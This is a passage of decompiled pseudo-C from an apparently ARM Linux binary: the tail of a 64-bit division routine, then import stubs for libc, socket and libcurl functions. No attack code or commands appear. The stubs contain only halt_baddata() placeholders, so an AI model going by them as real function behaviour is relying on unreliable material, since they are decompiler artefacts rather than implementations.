      } while (uVar9 != 0);
LAB_000143dc:
      uVar5 = uVar1 + param_1;
      iVar7 = param_2 + CARRY4(uVar1,param_1);
      param_1 = param_1 >> (uVar8 & 0xff) | param_2 << (uVar11 & 0xff) | param_2 >> (uVar10 & 0xff);
      param_2 = param_2 >> (uVar8 & 0xff);
      uVar9 = param_1 << (uVar8 & 0xff);
      uVar1 = uVar5 - uVar9;
      uVar2 = ((uVar2 + iVar7) -
              (param_2 << (uVar8 & 0xff) | param_1 << (uVar8 - 0x20 & 0xff) |
              param_1 >> (0x20 - uVar8 & 0xff))) - (uint)(uVar5 < uVar9);
    }
  }
  else {
    uVar1 = 0;
    uVar2 = uVar1;
  }
  if (param_5 != (uint *)0x0) {
    *param_5 = param_1;
    param_5[1] = param_2;
  }
  return CONCAT44(uVar2,uVar1);
}

// ---- _fini @ 00014440 ----

void _fini(void)

{
  return;
}

// ---- signal @ 00031000 ----
__sighandler_t signal(int __sig,__sighandler_t __handler)

{
                    /* signal@GLIBC_2.4 */
  halt_baddata();
}

// ---- pthread_mutex_lock @ 00031004 ----
int pthread_mutex_lock(pthread_mutex_t *__mutex)

{
                    /* pthread_mutex_lock@GLIBC_2.4 */
  halt_baddata();
}

// ---- rand @ 00031008 ----
int rand(void)

{
                    /* rand@GLIBC_2.4 */
  halt_baddata();
}

// ---- getpid @ 0003100c ----
__pid_t getpid(void)

{
                    /* getpid@GLIBC_2.4 */
  halt_baddata();
}

// ---- __fcntl_time64 @ 00031010 ----
void __fcntl_time64(void)

{
                    /* __fcntl_time64@GLIBC_2.34 */
  halt_baddata();
}

// ---- curl_multi_poll @ 00031014 ----
void curl_multi_poll(void)

{
                    /* curl_multi_poll@CURL_OPENSSL_4 */
  halt_baddata();
}

// ---- curl_global_init @ 00031018 ----
void curl_global_init(void)

{
                    /* curl_global_init@CURL_OPENSSL_4 */
  halt_baddata();
}

// ---- free @ 0003101c ----
void free(void *__ptr)

{
                    /* free@GLIBC_2.4 */
  halt_baddata();
}

// ---- inet_pton @ 00031020 ----
int inet_pton(int __af,char *__cp,void *__buf)

{
                    /* inet_pton@GLIBC_2.4 */
  halt_baddata();
}

// ---- curl_slist_free_all @ 00031024 ----
void curl_slist_free_all(void)

{
                    /* curl_slist_free_all@CURL_OPENSSL_4 */
  halt_baddata();
}

// ---- __select64 @ 00031028 ----
void __select64(void)

{
                    /* __select64@GLIBC_2.34 */
  halt_baddata();
}

// ---- curl_multi_remove_handle @ 0003102c ----
void curl_multi_remove_handle(void)

{
                    /* curl_multi_remove_handle@CURL_OPENSSL_4 */
  halt_baddata();
}

// ---- __setsockopt64 @ 00031030 ----
void __setsockopt64(void)

{
                    /* __setsockopt64@GLIBC_2.34 */
  halt_baddata();
}

// ---- curl_global_cleanup @ 00031034 ----
void curl_global_cleanup(void)

{
                    /* curl_global_cleanup@CURL_OPENSSL_4 */
  halt_baddata();
}

// ---- strncmp @ 00031038 ----
int strncmp(char *__s1,char *__s2,size_t __n)

{
                    /* strncmp@GLIBC_2.4 */
  halt_baddata();
}

// ---- uname @ 0003103c ----
int uname(utsname *__name)

{
                    /* uname@GLIBC_2.4 */
  halt_baddata();
}

// ---- puts @ 00031040 ----
int puts(char *__s)

{
                    /* puts@GLIBC_2.4 */
  halt_baddata();
}

// ---- rand_r @ 00031044 ----
int rand_r(uint *__seed)

{
                    /* rand_r@GLIBC_2.4 */
  halt_baddata();
}

// ---- sendto @ 00031048 ----
ssize_t sendto(int __fd,void *__buf,size_t __n,int __flags,sockaddr *__addr,socklen_t __addr_len)

{
                    /* sendto@GLIBC_2.4 */
  halt_baddata();
}

// ---- __getsockopt64 @ 0003104c ----
void __getsockopt64(void)

{
                    /* __getsockopt64@GLIBC_2.34 */
  halt_baddata();
}

// ---- setrlimit64 @ 00031050 ----
int setrlimit64(__rlimit_resource_t __resource,rlimit64 *__rlimits)

{
                    /* setrlimit64@GLIBC_2.4 */
  halt_baddata();
}

// ---- memset @ 00031054 ----
void * memset(void *__s,int __c,size_t __n)

{
                    /* memset@GLIBC_2.4 */
  halt_baddata();
}

// ---- pthread_self @ 00031058 ----
pthread_t pthread_self(void)

{
                    /* pthread_self@GLIBC_2.4 */
  halt_baddata();
}

// ---- srandom @ 0003105c ----
void srandom(uint __seed)

{
                    /* srandom@GLIBC_2.4 */
  halt_baddata();
}

// ---- pthread_detach @ 00031060 ----
int pthread_detach(pthread_t __th)

{
                    /* pthread_detach@GLIBC_2.34 */
  halt_baddata();
}

// ---- recv @ 00031064 ----
ssize_t recv(int __fd,void *__buf,size_t __n,int __flags)

{
                    /* recv@GLIBC_2.4 */
  halt_baddata();
}

// ---- __libc_start_main @ 00031068 ----
void __libc_start_main(void)

{
                    /* __libc_start_main@GLIBC_2.34 */
  halt_baddata();
}

// ---- __clock_gettime64 @ 0003106c ----
void __clock_gettime64(void)

{
                    /* __clock_gettime64@GLIBC_2.34 */
  halt_baddata();
}

// ---- snprintf @ 00031070 ----
int snprintf(char *__s,size_t __maxlen,char *__format,...)

{
                    /* snprintf@GLIBC_2.4 */
  halt_baddata();
}

// ---- close @ 00031074 ----
int close(int __fd)

{
                    /* close@GLIBC_2.4 */
  halt_baddata();
}

// ---- curl_multi_perform @ 00031078 ----
void curl_multi_perform(void)

{
                    /* curl_multi_perform@CURL_OPENSSL_4 */
  halt_baddata();
}

// ---- read @ 0003107c ----
ssize_t read(int __fd,void *__buf,size_t __nbytes)

{
                    /* read@GLIBC_2.4 */
  halt_baddata();
}

// ---- abort @ 00031080 ----
void abort(void)

{
                    /* abort@GLIBC_2.4 */
  halt_baddata();
}

// ---- __ctype_toupper_loc @ 00031084 ----
__int32_t ** __ctype_toupper_loc(void)

{
                    /* __ctype_toupper_loc@GLIBC_2.4 */
  halt_baddata();
}

// ---- memmove @ 00031088 ----
void * memmove(void *__dest,void *__src,size_t __n)

{
                    /* memmove@GLIBC_2.4 */
  halt_baddata();
}

// ---- __time64 @ 0003108c ----
void __time64(void)

{
                    /* __time64@GLIBC_2.34 */
  halt_baddata();
}

// ---- gethostbyname @ 00031090 ----
hostent * gethostbyname(char *__name)

{
                    /* gethostbyname@GLIBC_2.4 */
  halt_baddata();
}

// ---- pthread_join @ 00031094 ----
int pthread_join(pthread_t __th,void **__thread_return)

{
                    /* pthread_join@GLIBC_2.34 */
  halt_baddata();
}

// ---- open64 @ 00031098 ----
int open64(char *__file,int __oflag,...)

{
                    /* open64@GLIBC_2.4 */
  halt_baddata();
}

// ---- socket @ 0003109c ----
int socket(int __domain,int __type,int __protocol)

{
                    /* socket@GLIBC_2.4 */
  halt_baddata();
}

// ---- curl_easy_setopt @ 000310a0 ----
void curl_easy_setopt(void)

{
                    /* curl_easy_setopt@CURL_OPENSSL_4 */
  halt_baddata();
}

// ---- strstr @ 000310a4 ----
char * strstr(char *__haystack,char *__needle)

{
                    /* strstr@GLIBC_2.4 */
  halt_baddata();
}

// ---- curl_easy_cleanup @ 000310a8 ----
void curl_easy_cleanup(void)

{
                    /* curl_easy_cleanup@CURL_OPENSSL_4 */
  halt_baddata();
}

// ---- curl_slist_append @ 000310ac ----
void curl_slist_append(void)

{
                    /* curl_slist_append@CURL_OPENSSL_4 */
  halt_baddata();
}

// ---- strncasecmp @ 000310b0 ----
int strncasecmp(char *__s1,char *__s2,size_t __n)

{
                    /* strncasecmp@GLIBC_2.4 */
  halt_baddata();
}

// ---- curl_easy_init @ 000310b4 ----
void curl_easy_init(void)

{
                    /* curl_easy_init@CURL_OPENSSL_4 */
  halt_baddata();
}

// ---- sleep @ 000310b8 ----
uint sleep(uint __seconds)

{
                    /* sleep@GLIBC_2.4 */
  halt_baddata();
}

// ---- __nanosleep64 @ 000310bc ----
void __nanosleep64(void)

{
                    /* __nanosleep64@GLIBC_2.34 */
  halt_baddata();
}

// ---- raise @ 000310c0 ----
int raise(int __sig)

{
                    /* raise@GLIBC_2.4 */
  halt_baddata();
}

// ---- connect @ 000310c4 ----
int connect(int __fd,sockaddr *__addr,socklen_t __len)

{
                    /* connect@GLIBC_2.4 */
  halt_baddata();
}

// ---- sysconf @ 000310c8 ----
long sysconf(int __name)

{
                    /* sysconf@GLIBC_2.4 */
  halt_baddata();
}

// ---- calloc @ 000310cc ----
void * calloc(size_t __nmemb,size_t __size)

{
                    /* calloc@GLIBC_2.4 */
  halt_baddata();
}

// ---- memcpy @ 000310d0 ----
void * memcpy(void *__dest,void *__src,size_t __n)

{
                    /* memcpy@GLIBC_2.4 */
  halt_baddata();
}

// ---- strlen @ 000310d4 ----
size_t strlen(char *__s)

{
                    /* strlen@GLIBC_2.4 */
  halt_baddata();
}

// ---- curl_multi_setopt @ 000310d8 ----
void curl_multi_setopt(void)

{
                    /* curl_multi_setopt@CURL_OPENSSL_4 */
  halt_baddata();
}

// ---- curl_multi_init @ 000310dc ----
void curl_multi_init(void)

{
                    /* curl_multi_init@CURL_OPENSSL_4 */
  halt_baddata();
}

// ---- curl_multi_cleanup @ 000310e4 ----
void curl_multi_cleanup(void)

{
                    /* curl_multi_cleanup@CURL_OPENSSL_4 */
  halt_baddata();
}

// ---- random @ 000310e8 ----
long random(void)

{
                    /* random@GLIBC_2.4 */
  halt_baddata();
}

// ---- _exit @ 000310ec ----
void _exit(int __status)

{
                    /* _exit@GLIBC_2.4 */
  halt_baddata();
}

// ---- strcmp @ 000310f0 ----
int strcmp(char *__s1,char *__s2)

{
                    /* strcmp@GLIBC_2.4 */
  halt_baddata();
}

// ---- curl_multi_info_read @ 000310f4 ----
void curl_multi_info_read(void)

{
                    /* curl_multi_info_read@CURL_OPENSSL_4 */
  halt_baddata();
}

// ---- strtok_r @ 000310f8 ----
char * strtok_r(char *__s,char *__delim,char **__save_ptr)

{
                    /* strtok_r@GLIBC_2.4 */
  halt_baddata();
}

// ---- send @ 000310fc ----
ssize_t send(int __fd,void *__buf,size_t __n,int __flags)

{
                    /* send@GLIBC_2.4 */
  halt_baddata();
}

// ---- _ITM_deregisterTMCloneTable @ 00031100 ----
void _ITM_deregisterTMCloneTable(void)

{
  halt_baddata();
}

// ---- fflush @ 00031104 ----
int fflush(FILE *__stream)

{
                    /* fflush@GLIBC_2.4 */
  halt_baddata();
}

// ---- pthread_create @ 00031108 ----
int pthread_create(pthread_t *__newthread,pthread_attr_t *__attr,__start_routine *__start_routine,
                  void *__arg)

{
                    /* pthread_create@GLIBC_2.34 */
  halt_baddata();
}

// ---- curl_multi_add_handle @ 0003110c ----
void curl_multi_add_handle(void)

{
                    /* curl_multi_add_handle@CURL_OPENSSL_4 */
  halt_baddata();
}

// ---- __gmon_start__ @ 00031110 ----
void __gmon_start__(void)

{
  halt_baddata();
}

// ---- srand @ 00031114 ----
void srand(uint __seed)

{
                    /* srand@GLIBC_2.4 */
  halt_baddata();
}

// ---- _ITM_registerTMCloneTable @ 00031118 ----
void _ITM_registerTMCloneTable(void)

{
  halt_baddata();
}

// ---- strchr @ 0003111c ----
char * strchr(char *__s,int __c)

{
                    /* strchr@GLIBC_2.4 */
  halt_baddata();
}

// ---- __cxa_finalize @ 00031120 ----
void __cxa_finalize(void)

{
                    /* __cxa_finalize@GLIBC_2.4 */
  halt_baddata();
}

// ---- pthread_mutex_unlock @ 00031124 ----
int pthread_mutex_unlock(pthread_mutex_t *__mutex)

{
                    /* pthread_mutex_unlock@GLIBC_2.4 */
  halt_baddata();
}

// ---- strdup @ 00031128 ----
char * strdup(char *__s)

{
                    /* strdup@GLIBC_2.4 */
  halt_baddata();
}

// ---- __isoc23_strtol @ 0003112c ----
void __isoc23_strtol(void)

{
                    /* __isoc23_strtol@GLIBC_2.38 */
  halt_baddata();
}
